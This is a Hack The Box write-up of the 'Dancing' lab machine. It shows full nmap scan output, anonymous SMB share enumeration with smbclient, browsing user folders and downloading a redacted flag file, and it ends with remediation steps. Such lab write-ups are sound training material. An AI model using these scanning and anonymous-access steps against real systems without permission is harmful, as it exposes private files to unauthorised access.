# HTB — Dancing Writeup

![Platform: Hack The Box](https://img.shields.io/badge/Platform-Hack_The_Box-9FEF00?style=flat-square&logo=hackthebox&logoColor=white) ![OS: Windows](https://img.shields.io/badge/OS-Windows-0078D6?style=flat-square&logo=windows&logoColor=white)  ![Difficulty: Very Easy](https://img.shields.io/badge/Difficulty-Very_Easy-3FB950?style=flat-square)  ![Status: Rooted](https://img.shields.io/badge/Status-Rooted-238636?style=flat-square)

Dancing is a very easy Windows machine which introduces the Server Message Block (SMB) protocol, its enumeration and its exploitation when misconfigured to allow access without a password.

## Target Overview

| Field | Value |
| --- | --- |
| Machine Name | Dancing |
| IP Address | 10[.]129[.]1[.]12 |
| Operating System | Windows |
| Primary Vectors | SMB |
| Date Completed | 2026-12-30 |

## Methodology Checklist

- [x] Initial Enumeration
  - [x] Scan through all of the ports
- [x] Identify open ports
  - [x] Enumerate the ports individually
- [x] Check SMB shares
- [x] Look for an open share that we can exfiltrate files from
- [x] Exfiltrate flag from share

## Reconnaissance & Enumeration

Start with a full port enumeration and run default NSE scripts against open ports:

```bash
sudo nmap -sV -sC -p- 10.129.1.12 --min-rate=1000
```

<details>
<summary>Full Nmap output</summary>

```bash
	└─$ sudo nmap -sV -sC -p- 10.129.1.12 --min-rate=1000
	Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-30 15:32 +0800
	Nmap scan report for 10.129.1.12 (10.129.1.12)
	Host is up (0.25s latency).
	Not shown: 65524 closed tcp ports (reset)
	PORT      STATE SERVICE       VERSION
	135/tcp   open  msrpc         Microsoft Windows RPC
	139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
	445/tcp   open  microsoft-ds?
	5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
	|_http-title: Not Found
	|_http-server-header: Microsoft-HTTPAPI/2.0
	47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
	|_http-server-header: Microsoft-HTTPAPI/2.0
	|_http-title: Not Found
	49664/tcp open  msrpc         Microsoft Windows RPC
	49665/tcp open  msrpc         Microsoft Windows RPC
	49666/tcp open  msrpc         Microsoft Windows RPC
	49667/tcp open  msrpc         Microsoft Windows RPC
	49668/tcp open  msrpc         Microsoft Windows RPC
	49669/tcp open  msrpc         Microsoft Windows RPC
	Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

	Host script results:
	| smb2-time: 
	|   date: 2026-12-30T11:34:46
	|_  start_date: N/A
	| smb2-security-mode: 
	|   3.1.1: 
	|_    Message signing enabled but not required
	|_clock-skew: 3h59m59s

	Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 150.27 seconds
```

</details>

Individual enumeration against port 139, 445:

```bash
	└─$ sudo nmap -sV -sC -p 139,445 10.129.1.12 -A             
	Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-30 15:38 +0800
	Nmap scan report for 10.129.1.12 (10.129.1.12)
	Host is up (0.25s latency).

	PORT    STATE SERVICE       VERSION
	139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
	445/tcp open  microsoft-ds?
	Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
	Aggressive OS guesses: Microsoft Windows Server 2019 (94%), Microsoft Windows 10 1909 - 2004 (93%), Microsoft Windows Server 2016 (93%), Microsoft Windows Server 2012 R2 (92%), Microsoft Windows 10 1709 - 22H2 (91%), Microsoft Windows Server 2012 (90%), Microsoft Windows Server 2012 or Server 2012 R2 (90%), Microsoft Windows 7 SP1 (89%), Microsoft Windows 7 SP1 or Windows Server 2008 SP2 (89%), Microsoft Windows Windows 7 SP1 (89%)
	No exact OS matches for host (test conditions non-ideal).
	Network Distance: 2 hops
	Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

	Host script results:
	| smb2-security-mode: 
	|   3.1.1: 
	|_    Message signing enabled but not required
	| smb2-time: 
	|   date: 2026-12-30T11:38:44
	|_  start_date: N/A
	|_clock-skew: 3h59m58s

	TRACEROUTE (using port 445/tcp)
	HOP RTT       ADDRESS
	1   254.58 ms 10.10.14.1 (10.10.14.1)
	2   254.75 ms 10.129.1.12 (10.129.1.12)

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 38.23 seconds

```

Individual enumeration against port 135:

```bash
	└─$ sudo nmap -sV -sC -p 135 10.129.1.12 -A
    Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-30 15:40 +0800
	Nmap scan report for 10.129.1.12 (10.129.1.12)
	Host is up (0.25s latency).

	PORT    STATE SERVICE VERSION
	135/tcp open  msrpc   Microsoft Windows RPC
	Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
	Device type: general purpose
	Running (JUST GUESSING): Microsoft Windows 2019|10|2012|2022|11|2016 (97%)
	OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2016
	Aggressive OS guesses: Microsoft Windows Server 2019 (97%), Microsoft Windows 10 1909 - 2004 (96%), Microsoft Windows 10 1709 - 22H2 (94%), Microsoft Windows 10 1909 (92%), Microsoft Windows Server 2012 R2 (92%), Microsoft Windows Server 2022 (92%), Microsoft Windows 11 24H2 - 25H2 (91%), Microsoft Windows Server 2016 (90%), Microsoft Windows 10 21H2 (90%), Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (89%)
	No exact OS matches for host (test conditions non-ideal).
	Network Distance: 2 hops
	Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

	TRACEROUTE (using port 135/tcp)
	HOP RTT       ADDRESS
	1   245.90 ms 10.10.14.1 (10.10.14.1)
	2   246.06 ms 10.129.1.12 (10.129.1.12)

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 17.48 seconds
```

Enumerating SMB Share:

```bash
SMBClient Checking Shares:
	smbclient -N -L //10.129.1.12

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        WorkShares      Disk      
	Reconnecting with SMB1 for workgroup listing.
	do_connect: Connection to 10.129.1.12 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
	Unable to connect with SMB1 -- no workgroup available
```

## Initial Foothold

Using SMBClient ang going through the correct share:

```bash
	└─$ smbclient -N //10.129.1.12/WorkShares 
	Try "help" to get a list of possible commands.
	smb: \> help
	?              allinfo        altname        archive        backup         
	blocksize      cancel         case_sensitive cd             chmod          
	chown          close          del            deltree        dir            
	du             echo           exit           get            getfacl        
	geteas         hardlink       help           history        iosize         
	lcd            link           lock           lowercase      ls             
	l              mask           md             mget           mkdir          
	mkfifo         more           mput           newer          notify         
	open           posix          posix_encrypt  posix_open     posix_mkdir    
	posix_rmdir    posix_unlink   posix_whoami   print          prompt         
	put            pwd            q              queue          quit           
	readlink       rd             recurse        reget          rename         
	reput          rm             rmdir          showacls       setea          
	setmode        scopy          stat           symlink        tar            
	tarmode        timeout        translate      unlock         volume         
	vuid           wdel           logon          listconnect    showconnect    
	tcon           tdis           tid            utimes         logoff         
	..             !              
	smb: \> ls
	  .                                   D        0  Mon Mar 29 16:22:01 2021
	  ..                                  D        0  Mon Mar 29 16:22:01 2021
	  Amy.J                               D        0  Mon Mar 29 17:08:24 2021
	  James.P                             D        0  Thu Jun  3 16:38:03 2021

		        5114111 blocks of size 4096. 1750471 blocks available
```

Navigating through Amy and James directory:

`note: the terminal output was trimmed/combined for readability.`

```bash
	smb: \> cd Amy.J\
	smb: \Amy.J\> ls
	  .                                   D        0  Mon Mar 29 17:08:24 2021
	  ..                                  D        0  Mon Mar 29 17:08:24 2021
	  worknotes.txt                       A       94  Fri Mar 26 19:00:37 2021

                5114111 blocks of size 4096. 1750460 blocks available
        
	smb: \> cd James.P\
	smb: \James.P\> ls
	  .                                   D        0  Thu Jun  3 16:38:03 2021
	  ..                                  D        0  Thu Jun  3 16:38:03 2021
	  flag.txt                            A       32  Mon Mar 29 17:26:57 2021

		 5114111 blocks of size 4096. 1750460 blocks available
```

## File Exfiltration

```bash
Exfiltrating flag from James:
	
	smb: \> get James.P\flag.txt 
	getting file \James.P\flag.txt of size 32 as James.P\flag.txt (0.0 KiloBytes/sec) (average 0.1 KiloBytes/sec)
```

## Flags & Proof

| Flag | Status | Notes |
| --- | --- | --- |
| flag.txt | Captured | HTB{REDACTED} |

![screenshot 77953d](./assets/screenshot-77953d.webp)

![screenshot 86b08a](./assets/screenshot-86b08a.png)

## Remediation & Mitigations

- [ ] Block no-password access to WorkShares - Remove Everyone and Guest from the folder share so people must log in
- [ ] Turn on required SMB signing - Stop attackers from tampering with or relaying SMB traffic
- [ ] Move sensitive files out of shared folders - Do not leave notes, passwords, or flags in open shares like WorkShares
- [ ] Sync the system clock - Turn on automatic time sync so logins and logs stay accurate
